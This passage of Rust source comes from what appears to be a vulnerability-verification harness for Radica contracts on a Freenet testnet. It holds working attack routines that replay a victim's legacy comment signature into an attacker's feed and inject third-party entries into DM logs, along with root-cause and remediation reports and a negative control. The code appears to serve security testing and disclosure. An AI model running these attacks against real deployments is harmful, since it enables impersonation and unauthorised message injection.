                "v3_control": {"update_ok": r2.is_update_ok(), "error": err2, "stored": v3_present, "rejected_for_pow": v3_rejected_pow, "pow_bits": c2_pow},
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(inst.db_id),
    })
}

// ===========================================================================
// FDA-R-05B  radica.feed-legacy-comment-replay
// ===========================================================================

pub async fn attack_feed_legacy_comment_replay(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let (inst, fresh) = existing_or_fresh_feed(
        state,
        &env,
        ctx,
        keys::ATTACKER_LABEL,
        "replay",
        "feed legacy comment replay (attacker feed)",
    )
    .await?;
    let node = pick_node(ctx, &inst);
    let ws0 = inst.ws(node)?.to_string();
    let attacker_hex = keys::pubkey_hex(keys::ATTACKER_LABEL);
    let victim_hex = keys::pubkey_hex(keys::VICTIM_LABEL);
    let now = now_ms();
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    let base = get_state_at(&inst, node).await?;
    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "attacker feed state before comment replay",
        base.clone(),
        json!({"len": base.len(), "hash": blake3_hex(&base)}),
    ));

    // Victim signs a legacy comment for post_id P (in the victim's own feed in reality; the
    // legacy message does not include the feed owner).
    let post_id = format!("loophole-replay-{}", unique_suffix("r"));
    let victim_comment_id = "loophole-vic-comment-1";
    let text = "I never commented in this feed";
    let victim_comment = rc::make_comment_legacy(keys::VICTIM_LABEL, victim_comment_id, &post_id, text, T);
    let victim_key = format!("{}:{}", victim_comment.author, victim_comment.id);
    // Attacker's post with the same client-chosen id P.
    let attacker_post = rc::make_post(keys::ATTACKER_LABEL, &post_id, "replay target post", now - 60_000, true);
    let mut delta1 = rc::FeedState {
        owner: attacker_hex.clone(),
        ..Default::default()
    };
    let mut p_with = attacker_post.clone();
    p_with.comments.insert(victim_key.clone(), victim_comment.clone());
    delta1.posts.insert(post_id.clone(), p_with);
    let delta1_bytes = delta1.to_bytes()?;
    let r1 = send_update(&inst, node, "delta", &delta1_bytes, BIG_TIMEOUT).await?;
    let after1 = get_state_at(&inst, node).await?;
    let state1 = rc::FeedState::from_bytes(&after1)?;
    let stored = state1.posts.get(&post_id).and_then(|p| p.comments.get(&victim_key)).cloned();
    let replay_accepted = r1.is_update_ok()
        && stored
            .as_ref()
            .map(|c| c.author == victim_hex && c.text == text && c.v.is_none() && c.sig == victim_comment.sig)
            .unwrap_or(false);
    observations.push(format!(
        "victim legacy comment replayed into attacker feed on post '{post_id}': update_ok={}, accepted={replay_accepted}, stored_author={:?}",
        r1.is_update_ok(),
        stored.as_ref().map(|c| c.author.clone())
    ));
    steps.push(format!(
        "Victim-signed legacy comment (radica/comment/v2, no feed owner in the message) copied into the attacker's feed under an attacker post with the same post_id '{post_id}': update_ok={}, accepted={replay_accepted}, comment attributed to the victim.",
        r1.is_update_ok()
    ));

    // Control: a v3 comment signed by the victim for the victim's own feed (owner=victim)
    // replayed into the attacker's feed fails the owner-bound signature check. The nonce is
    // ground so the attacker-owner v3 message still has >= 12 bits of PoW: that way the
    // rejection is reached at the signature check ("bad signature"), not at the PoW gate.
    let mut c3 = rc::make_comment_v3(keys::VICTIM_LABEL, &victim_hex, "loophole-vic-v3", &post_id, "v3 comment in my own feed", T, false);
    loop {
        if rc::pow_bits(&rc::comment_msg3(&attacker_hex, &c3)) >= rc::POW_BITS {
            break;
        }
        c3.nonce += 1;
    }
    // Re-sign the victim-owner message with the ground nonce (valid in the victim's own feed).
    c3.sig = rc::sign_hex(keys::VICTIM_LABEL, &rc::comment_msg3(&victim_hex, &c3));
    let c3_key = format!("{}:{}", c3.author, c3.id);
    let mut delta2 = rc::FeedState {
        owner: attacker_hex.clone(),
        ..Default::default()
    };
    let mut p2 = attacker_post.clone();
    p2.comments.insert(c3_key.clone(), c3.clone());
    delta2.posts.insert(post_id.clone(), p2);
    let delta2_bytes = delta2.to_bytes()?;
    let r2 = send_update(&inst, node, "delta", &delta2_bytes, BIG_TIMEOUT).await?;
    let err2 = r2.error.clone().unwrap_or_default();
    let after2 = get_state_at(&inst, node).await?;
    let state2 = rc::FeedState::from_bytes(&after2)?;
    let v3_present = state2.posts.get(&post_id).map(|p| p.comments.contains_key(&c3_key)).unwrap_or(false);
    // The v3 message binds the feed owner; replaying it under a different owner fails either
    // the owner-bound signature or the PoW computed over that owner. Both are valid rejections.
    let v3_rejected = !r2.is_update_ok()
        && !v3_present
        && (err2.contains("bad signature") || err2.contains("not enough proof of work"));
    observations.push(format!(
        "control: victim v3 comment signed for owner=victim replayed into attacker feed: update_ok={}, error={err2:?}, rejected={v3_rejected}, stored={v3_present}",
        r2.is_update_ok()
    ));
    steps.push(format!(
        "Control: the same victim's v=3 comment (message binds the feed owner) replayed into the attacker's feed was rejected with {err2:?} (not stored={}).",
        !v3_present
    ));

    let proven = replay_accepted && v3_rejected;
    if proven {
        facts.push(format!(
            "FDA-R-05B: a victim-signed legacy comment (radica/comment/v2, no feed owner) replayed into the attacker's feed on post '{post_id}' was accepted and attributed to the victim (instance {}); the v3 control was rejected with 'bad signature'.",
            inst.freenet_id
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "On real radica_feed.wasm, a victim's legacy comment signed for a post id in the victim's feed replayed into the attacker's feed under an attacker-chosen post with the same id '{post_id}' was accepted (update_ok={}, author={:?}); a v=3 comment from the same victim rejected with {err2:?} because it binds the feed owner.",
            r1.is_update_ok(),
            stored.as_ref().map(|c| c.author.clone())
        ),
        root_cause: "The legacy comment message `radica/comment/v2:<id>:<post_id>:<author>:<text>:<timestamp>` omits the feed owner, and post ids are arbitrary client-chosen strings. A victim's legacy signature therefore verifies in any feed that contains a post with the same post_id, attributing the comment to the victim.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Bind the feed owner (and ideally the contract instance) into all comment signatures; stop accepting legacy v=None comments in new updates (or verify them only for records already present); include the feed owner in post ids or verify post ids against the feed owner.".to_string(),
        target: format!("radica_feed.wasm instance {}", inst.freenet_id),
        facts: facts.clone(),
        evidence: {
            evidence.push(json_draft(
                EvidenceKind::Request,
                "legacy comment replay requests",
                &json!({
                    "attacker_feed": {"node": node, "ws_url": ws0, "freenet_instance_id": inst.freenet_id, "params_hex": inst.params_hex, "owner": attacker_hex},
                    "replayed_legacy_comment": {"key": victim_key, "author": victim_hex, "id": victim_comment_id, "post_id": post_id, "text": text, "ts": T, "v": null, "sig_prefix": victim_comment.sig.chars().take(16).collect::<String>(), "message": rc::comment_msg2(&victim_comment)},
                    "v3_control": {"key": c3_key, "author": victim_hex, "id": c3.id, "post_id": post_id, "v": 3, "nonce": c3.nonce, "signed_for_owner": victim_hex, "message": rc::comment_msg3(&victim_hex, &c3)},
                    "update1_len": delta1_bytes.len(),
                    "update2_len": delta2_bytes.len(),
                }),
            ));
            evidence.push(json_draft(
                EvidenceKind::Response,
                "legacy comment replay responses",
                &json!({
                    "legacy_replay": {"update_ok": r1.is_update_ok(), "response": r1.response, "error": r1.error, "accepted": replay_accepted, "stored_comment": stored},
                    "v3_control": {"update_ok": r2.is_update_ok(), "response": r2.response, "error": err2, "rejected": v3_rejected, "stored": v3_present},
                }),
            ));
            evidence.push(bytes_draft(
                EvidenceKind::StateAfter,
                "attacker feed state after replay (victim comment attributed)",
                after1.clone(),
                json!({"hash": blake3_hex(&after1), "description": feed_compact(&state1, &victim_key, now)}),
            ));
            evidence.push(bytes_draft(
                EvidenceKind::StateAfter,
                "attacker feed state after rejected v3 control",
                after2.clone(),
                json!({"hash": blake3_hex(&after2)}),
            ));
            evidence
        },
        details: base_details(
            &inst,
            json!({
                "fresh_instance": fresh,
                "node": node,
                "post_id": post_id,
                "victim_legacy_comment": {"key": victim_key, "author": victim_hex, "id": victim_comment_id, "ts": T, "v": null},
                "legacy_replay_accepted": replay_accepted,
                "legacy_update_ok": r1.is_update_ok(),
                "v3_control": {"key": c3_key, "signed_owner": victim_hex, "rejected": v3_rejected, "error": err2, "update_ok": r2.is_update_ok(), "stored": v3_present},
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(inst.db_id),
    })
}

// ===========================================================================
// FDA-R-06  radica.log-dm-acl
// ===========================================================================

pub async fn attack_log_dm_acl(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let unique = unique_suffix("dm");
    // Fresh participant keys keep the exact production `radica/dm/<pkA>:<pkB>|...` shape while
    // avoiding collisions with earlier runs on a long-lived testnet.
    let pa_label = format!("freenet-loophole:dm-peer-a:{unique}");
    let pb_label = format!("freenet-loophole:dm-peer-b:{unique}");
    let pa_hex = keys::pubkey_hex(&pa_label);
    let pb_hex = keys::pubkey_hex(&pb_label);
    let attacker_hex = keys::pubkey_hex(keys::ATTACKER_LABEL);
    let params = format!("radica/dm/{pa_hex}:{pb_hex}|/v1/contract/web/radica/").into_bytes();
    let params_hex = hex::encode(&params);
    let (owner_kind, evicts) = rc::log_kind(&params);
    let now = now_ms();
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    let mut inst = if ctx.instance_id.is_empty() {
        fresh_log(state, &env.testnet_id, "dm ACL log", &params, None).await?
    } else {
        let c = load_instance_ctx(state, &ctx.instance_id).await?;
        if c.kind != "radica_log" {
            return Err(anyhow!("instance {} is not radica_log", ctx.instance_id));
        }
        c
    };
    let node = pick_node(ctx, &inst);
    let ws0 = inst.ws(node)?.to_string();
    // If a caller-supplied instance has different params, inspect them instead.
    if !ctx.instance_id.is_empty() {
        let (k, e) = rc::log_kind(&inst.params);
        observations.push(format!("caller-supplied DM instance params; kind owner={k:?}, evicts={e}"));
    }
    let base = get_state_at(&inst, node).await?;
    let _ = &mut inst;
    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "DM log state before third-party injection",
        base.clone(),
        json!({"len": base.len(), "hash": blake3_hex(&base)}),
    ));

    // 1) Non-participant attacker C injects a valid v2 entry (with PoW, since owner is None).
    let entry_c = rc::log_entry_v2(
        keys::ATTACKER_LABEL,
        &params_hex,
        "dm-inject-loophole",
        now.saturating_sub(1_000),
        "{\"type\":\"dm_message\",\"text\":\"injected by non-participant C\"}",
    );
    let delta1 = rc::log_state_from(vec![entry_c.clone()]).to_bytes()?;
    let req1 = request_payload(
        "UpdateData::Delta",
        node,
        &ws0,
        &inst.freenet_id,
        &params_hex,
        Some(&delta1),
        json!({"entry": {"author": attacker_hex, "id": entry_c.id, "ts": entry_c.ts, "v": 2}, "reason": "third-party write into a DM log"}),
    );
    let r1 = send_update(&inst, node, "delta", &delta1, BIG_TIMEOUT).await?;
    let after1 = get_state_at(&inst, node).await?;
    let state1 = rc::LogState::from_bytes(&after1)?;
    let injected_present = state1.entry_by_id("dm-inject-loophole").map(|e| e.author == attacker_hex).unwrap_or(false);
    let injected_ok = r1.is_update_ok() && injected_present;
    observations.push(format!(
        "non-participant C v2 entry into dm/<A>:<B>: update_ok={}, stored={injected_present}, entries={}",
        r1.is_update_ok(),
        state1.entries.len()
    ));
    steps.push(format!(
        "Signed a v2 DM entry as unrelated attacker key {attacker_hex} (not A or B) and sent it as a Delta: update_ok={}, stored={injected_present} (entries={}).",
        r1.is_update_ok(),
        state1.entries.len()
    ));

    // 2) Future-dated entry is dropped for everyone, including participants: kind().owner is None.
    let future_ts = now + 24 * 3600 * 1000;
    let entry_future = rc::log_entry_v2(
        keys::ATTACKER_LABEL,
        &params_hex,
        "dm-inject-future",
        future_ts,
        "{\"type\":\"dm_message\",\"text\":\"future-dated injection\"}",
    );
    let delta2 = rc::log_state_from(vec![entry_future.clone()]).to_bytes()?;
    let r2 = send_update(&inst, node, "delta", &delta2, BIG_TIMEOUT).await?;
    let after2 = get_state_at(&inst, node).await?;
    let state2 = rc::LogState::from_bytes(&after2)?;
    let future_present = state2.entry_by_id("dm-inject-future").is_some();
    let future_dropped = r2.is_update_ok() && !future_present;
    observations.push(format!(
        "future-dated (now+24h) C entry: update_ok={}, stored={future_present}, dropped={future_dropped}",
        r2.is_update_ok()
    ));
    steps.push(format!(
        "A future-dated attacker entry (ts=now+24h) was dropped by merge_at ({future_dropped}) because log_kind(params) reports owner={owner_kind:?} and evicts={evicts}: the colon-pair name is not a 64-hex owner, so neither participant is owner-protected."
    ));

    let proven = injected_ok && future_dropped && owner_kind.is_none() && evicts;
    if proven {
        facts.push(format!(
            "FDA-R-06: a Radica DM log shaped like production `radica/dm/<pkA>:<pkB>|...` accepted a valid entry from non-participant key {attacker_hex} (entry dm-inject-loophole stored); log_kind reports owner=None and evicts=true, so a future-dated entry by the same outsider was dropped by the skew check (both participants need PoW and have no owner protection)."
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "On real radica_log.wasm with DM parameters (participants A={pa_hex}, B={pb_hex}), an entry signed by unrelated attacker key {attacker_hex} was accepted and stored via UpdateData::Delta (update_ok={}, stored={injected_present}). log_kind(params) returns owner={owner_kind:?}, evicts={evicts}: the colon-pair name is not treated as owned, so future-dated entries by outsiders are dropped ({future_dropped}) and both participants need PoW.",
            r1.is_update_ok()
        ),
        root_cause: "log-contract check() verifies only the entry signature by its own author and PoW; it never checks that the author is one of the two DM participants. kind() only recognises an owner when the last name segment is a 64-hex key, so `dm/<pkA>:<pkB>` is an ownerless chat log (evicts=true, no participant protection).".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Enforce participant-only authorship in check() for dm/<pkA>:<pkB> logs (and room membership for room logs); parse both participant keys explicitly rather than relying on the last-segment owner heuristic; add per-author caps for DM/room logs.".to_string(),
        target: format!("radica_log.wasm (DM) instance {}", inst.freenet_id),
        facts: facts.clone(),
        evidence: {
            evidence.push(json_draft(
                EvidenceKind::Request,
                "DM ACL requests",
                &json!({
                    "params_hex": params_hex,
                    "params_utf8": String::from_utf8_lossy(&params),
                    "participants": {"A": pa_hex, "B": pb_hex},
                    "third_party": attacker_hex,
                    "log_kind": {"owner": owner_kind, "evicts": evicts},
                    "inject_entry": {"author": entry_c.author, "id": entry_c.id, "ts": entry_c.ts, "v": 2, "body": entry_c.body, "sig_prefix": entry_c.sig.chars().take(16).collect::<String>()},
                    "inject_request": req1,
                    "future_entry": {"author": entry_future.author, "id": entry_future.id, "ts": entry_future.ts, "v": 2},
                }),
            ));
            evidence.push(json_draft(
                EvidenceKind::Response,
                "DM ACL responses",
                &json!({
                    "inject": {"update_ok": r1.is_update_ok(), "response": r1.response, "error": r1.error, "stored": injected_present, "entries_after": state1.entries.len()},
                    "future": {"update_ok": r2.is_update_ok(), "response": r2.response, "error": r2.error, "stored": future_present, "dropped": future_dropped},
                }),
            ));
            evidence.push(bytes_draft(
                EvidenceKind::StateAfter,
                "DM log state after third-party injection",
                after1.clone(),
                json!({"hash": blake3_hex(&after1), "entries": rc::describe_log(&state1)}),
            ));
            evidence
        },
        details: base_details(
            &inst,
            json!({
                "node": node,
                "participants": {"A": pa_hex, "B": pb_hex},
                "third_party": attacker_hex,
                "log_kind_owner": owner_kind,
                "log_kind_evicts": evicts,
                "third_party_entry_accepted": injected_ok,
                "future_third_party_entry_dropped": future_dropped,
                "entries_after_injection": state1.entries.len(),
                "injected_entry_id": entry_c.id,
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(inst.db_id),
    })
}

// ===========================================================================
// control.feed-legacy-profile
// ===========================================================================

pub async fn control_feed_legacy_profile(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let node_index = ctx.node_index.unwrap_or(0);
    let victim_hex = keys::pubkey_hex(keys::VICTIM_LABEL);
    let attacker_hex = keys::pubkey_hex(keys::ATTACKER_LABEL);
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    let genuine = rc::make_profile_v3(keys::VICTIM_LABEL, "Victim", "loophole bio", "", &victim_hex, T, Some(3));
    let legacy_v2 = rc::make_profile_v2(keys::VICTIM_LABEL, "Victim", "loophole bio", "", &attacker_hex, T);
    let mut tampered = genuine.clone();
    tampered.enc_pub = attacker_hex.clone();
    tampered.updated_at = T + 1; // newer than genuine so merge would verify it
    let v_none_v3 = rc::make_profile_v3(keys::VICTIM_LABEL, "Victim", "loophole bio", "", &victim_hex, T + 2, None);

    let state_for = |profile: &rc::ProfileInfo| -> Result<Vec<u8>> {
        let mut s = rc::empty_feed(keys::VICTIM_LABEL);
        s.profile = Some(profile.clone());
        s.to_bytes()
    };

    async fn try_first_put(
        state: &Arc<AppState>,
        testnet_id: &str,
        params_hex: &str,
        state_bytes: &[u8],
        name: &str,
    ) -> std::result::Result<ContractInstance, String> {
        crate::freenet::import_instance(
            state,
            testnet_id,
            ImportContractRequest {
                artifact_id: FEED_ARTIFACT.to_string(),
                name: Some(name.to_string()),
                params_hex: Some(params_hex.to_string()),
                state_hex: Some(hex::encode(state_bytes)),
                all_nodes: false,
            },
        )
        .await
        .map_err(|e| format!("{e:#}"))
    }

    // 1) Legacy profile/v2 signature (no enc_pub) on a fresh feed -> must be rejected.
    let v2_state = state_for(&legacy_v2)?;
    let v2_params_hex = hex::encode(rc::feed_params(keys::VICTIM_LABEL, &unique_suffix("prof-v2")));
    let v2_result = try_first_put(state, &env.testnet_id, &v2_params_hex, &v2_state, "profile v2 control").await;
    let v2_rejected = v2_result.is_err();
    let v2_error = v2_result.err();
    observations.push(format!(
        "legacy profile/v2 record (no enc_pub, signed over radica/profile/v2) first PUT: rejected={v2_rejected}, error={v2_error:?}"
    ));
    steps.push(format!(
        "Signed a profile over the documented legacy `radica/profile/v2:...` message (no enc_pub) with v absent and first-PUT it to a fresh feed: rejected={v2_rejected} ({v2_error:?})."
    ));

    // 2) Genuine profile/v3 (v=3) with enc_pub = victim key -> accepted.
    let gen_state = state_for(&genuine)?;
    let gen_params_hex = hex::encode(rc::feed_params(keys::VICTIM_LABEL, &unique_suffix("prof-v3")));
    let gen_result = try_first_put(state, &env.testnet_id, &gen_params_hex, &gen_state, "profile v3 genuine").await;
    let gen_ok = gen_result.is_ok();
    let gen_error = gen_result.as_ref().err().cloned();
    let (gen_stored_enc, gen_state_bytes, gen_inst) = if let Ok(inst_rec) = &gen_result {
        let inst = load_instance_ctx(state, &inst_rec.id).await?;
        let node = node_index.min(inst.node_count.saturating_sub(1));
        let bytes = get_state_at(&inst, node).await?;
        let parsed = rc::FeedState::from_bytes(&bytes)?;
        (parsed.profile.as_ref().map(|p| p.enc_pub.clone()), Some(bytes), Some(inst))
    } else {
        (None, None, None)
    };
    observations.push(format!(
        "genuine profile/v3 record (enc_pub=victim) first PUT: accepted={gen_ok}, stored enc_pub={gen_stored_enc:?}, error={gen_error:?}"
    ));
    steps.push(format!(
        "Signed a genuine profile over the deployed `radica/profile/v4|...` v3 message including enc_pub=victim and first-PUT it: accepted={gen_ok}, stored enc_pub={gen_stored_enc:?}."
    ));

    // 3) Tampered enc_pub with the genuine signature -> fresh PUT rejected; update rejected.
    let mut tampered_put = genuine.clone();
    tampered_put.enc_pub = attacker_hex.clone();
    let tamp_state = state_for(&tampered_put)?;
    let tamp_params_hex = hex::encode(rc::feed_params(keys::VICTIM_LABEL, &unique_suffix("prof-tamper")));
    let tamp_result = try_first_put(state, &env.testnet_id, &tamp_params_hex, &tamp_state, "profile tampered PUT").await;
    let tampered_put_rejected = tamp_result.is_err();
    let tampered_put_error = tamp_result.err();
    observations.push(format!(
        "tampered enc_pub with genuine signature, fresh first PUT: rejected={tampered_put_rejected}, error={tampered_put_error:?}"
    ));

    let mut update_result = Value::Null;
    let mut update_rejected = false;
    let mut update_unchanged = false;
    let mut update_error = String::new();
    if let Some(inst) = &gen_inst {
        let node = node_index.min(inst.node_count.saturating_sub(1));
        let mut delta = rc::FeedState {
            owner: victim_hex.clone(),
            ..Default::default()
        };
        delta.profile = Some(tampered.clone());
        let delta_bytes = delta.to_bytes()?;
        let r = send_update(inst, node, "delta", &delta_bytes, BIG_TIMEOUT).await?;
        update_result = response_payload(&r);
        update_error = r.error.clone().unwrap_or_default();
        let after = get_state_at(inst, node).await?;
        let parsed = rc::FeedState::from_bytes(&after)?;
        update_unchanged = parsed.profile.as_ref().map(|p| p.enc_pub == victim_hex).unwrap_or(false);
        update_rejected = !r.is_update_ok() && update_error.contains("bad signature") && update_unchanged;
        observations.push(format!(
            "tampered enc_pub (updated_at=T+1, sig from T) delivered via UpdateData::Delta: update_ok={}, error={update_error:?}, rejected={update_rejected}, stored enc_pub still victim={update_unchanged}",
            r.is_update_ok()
        ));
        steps.push(format!(
            "Replayed the genuine signature with enc_pub swapped to the attacker and updated_at bumped: fresh PUT rejected={tampered_put_rejected}, and UpdateData::Delta rejected={update_rejected} with {update_error:?}; the stored enc_pub remained the victim's."
        ));
    }

    // 4) v=None profile signed over the profile/v3 message (what the deployed wasm verifies for
    //    v=None) is accepted: explains the record-compat gap.
    let vnone_state = state_for(&v_none_v3)?;
    let vnone_params_hex = hex::encode(rc::feed_params(keys::VICTIM_LABEL, &unique_suffix("prof-vnone")));
    let vnone_result = try_first_put(state, &env.testnet_id, &vnone_params_hex, &vnone_state, "profile vnone v3-msg").await;
    let vnone_ok = vnone_result.is_ok();
    let vnone_error = vnone_result.err();
    observations.push(format!(
        "v=None profile signed over the profile/v3 message (with enc_pub): first PUT accepted={vnone_ok}, error={vnone_error:?}"
    ));

    evidence.push(json_draft(
        EvidenceKind::Note,
        "profile signature domain cases",
        &json!({
            "genuine_v3": {"v": genuine.v, "display_name": genuine.display_name, "enc_pub": genuine.enc_pub, "updated_at": genuine.updated_at, "signed_message": format!("radica/profile/v4|...enc_pub..."), "sig_prefix": genuine.sig.chars().take(16).collect::<String>()},
            "legacy_v2": {"v": legacy_v2.v, "enc_pub": legacy_v2.enc_pub, "updated_at": legacy_v2.updated_at, "signed_message": format!("radica/profile/v2:{}:Victim:loophole bio::{}", victim_hex, T), "sig_prefix": legacy_v2.sig.chars().take(16).collect::<String>()},
            "tampered": {"v": tampered.v, "enc_pub": tampered.enc_pub, "updated_at": tampered.updated_at, "sig_prefix": tampered.sig.chars().take(16).collect::<String>(), "note": "enc_pub swapped to attacker while keeping the genuine signature"},
            "v_none_over_v3_message": {"v": v_none_v3.v, "enc_pub": v_none_v3.enc_pub, "updated_at": v_none_v3.updated_at},
            "victim": victim_hex,
            "attacker": attacker_hex,
        }),
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "profile control results",
        &json!({
            "legacy_v2_put": {"rejected": v2_rejected, "error": v2_error},
            "genuine_v3_put": {"accepted": gen_ok, "stored_enc_pub": gen_stored_enc, "error": gen_error},
            "tampered_put": {"rejected": tampered_put_rejected, "error": tampered_put_error},
            "tampered_update": {"rejected": update_rejected, "error": update_error, "response": update_result, "stored_enc_pub_unchanged": update_unchanged},
            "v_none_over_v3_message_put": {"accepted": vnone_ok, "error": vnone_error},
        }),
    ));
    if let Some(bytes) = &gen_state_bytes {
        evidence.push(bytes_draft(
            EvidenceKind::StateAfter,
            "feed state with accepted genuine profile/v3 (enc_pub=victim)",
            bytes.clone(),
            json!({"hash": blake3_hex(bytes), "stored_enc_pub": gen_stored_enc}),
        ));
    }

    let control_holds = v2_rejected && gen_ok && tampered_put_rejected && update_rejected && update_unchanged;
    if control_holds {
        facts.push(format!(
            "FDA control holds: the deployed radica_feed.wasm verifies enc_pub as part of the profile signature — legacy profile/v2 records were rejected, a genuine profile/v3 with enc_pub=victim was accepted and stored, and swapping enc_pub to the attacker was rejected both on first PUT and on UpdateData::Delta ('bad signature')."
        ));
        facts.push(
            "The only issue is a record-compatibility gap: historical profile/v2 records are rejected by the deployed wasm; no unsigned enc_pub exploit exists."
                .to_string(),
        );
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven: control_holds,
        confidence: Confidence::High,
        severity: def.severity,
        title: if control_holds { def.name.clone() } else { format!("{} — CONTROL FAILED", def.name) },
        summary: format!(
            "Negative control on real radica_feed.wasm: a profile signed over the documented legacy profile/v2 message (no enc_pub) was rejected on first PUT (rejected={v2_rejected}); a genuine profile signed over the deployed v3/v4 message including enc_pub=victim was accepted and stored (accepted={gen_ok}, enc_pub={gen_stored_enc:?}); swapping enc_pub to the attacker was rejected on fresh PUT (rejected={tampered_put_rejected}) and on UpdateData::Delta (rejected={update_rejected}, error={update_error:?}); the stored enc_pub stayed the victim's. A v=None profile signed over the v3 message was accepted ({vnone_ok}), showing the deployed code verifies enc_pub even when v is absent — the earlier unsigned-enc_pub hypothesis is disproven."
        ),
        root_cause: "Negative control / correction: the deployed contract verifies `radica/profile/v3` (v=None) or `radica/profile/v4` (v=3) including enc_pub, so enc_pub is signature-covered; historical profile/v2 records are rejected (compatibility gap). The earlier report's claim of an unsigned legacy enc_pub was based on the doc comment, not the deployed wasm.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "No security remediation required for the profile signature; optionally restore compatibility for historical profile/v2 records by verifying the documented v2 message for pre-existing records only, while continuing to sign enc_pub for new records.".to_string(),
        target: format!(
            "radica_feed.wasm instance {}",
            gen_inst.as_ref().map(|i| i.freenet_id.as_str()).unwrap_or("(fresh PUT rejected)")
        ),
        facts: facts.clone(),
        evidence,
        details: {
            let mut d = json!({
                "node": node_index,
                "victim": victim_hex,
                "attacker": attacker_hex,
                "v2_profile_rejected": v2_rejected,
                "v2_error": v2_error,
                "genuine_v3_accepted": gen_ok,
                "genuine_stored_enc_pub": gen_stored_enc,
                "genuine_error": gen_error,
                "tampered_put_rejected": tampered_put_rejected,
                "tampered_put_error": tampered_put_error,
                "tampered_update_rejected": update_rejected,
                "tampered_update_error": update_error,
                "stored_enc_pub_unchanged": update_unchanged,
                "v_none_over_v3_message_accepted": vnone_ok,
                "control_holds": control_holds,
            });
            if let Some(inst) = &gen_inst {
                if let Some(o) = d.as_object_mut() {
                    o.insert("instance_id".into(), json!(inst.db_id));
                    o.insert("freenet_instance_id".into(), json!(inst.freenet_id));
                    o.insert("testnet_id".into(), json!(inst.testnet_id));
                }
            }
            d
        },
    };
    Ok(AttackRun {
        result,
        instance_id: gen_inst.as_ref().map(|i| i.db_id.clone()),
    })
}
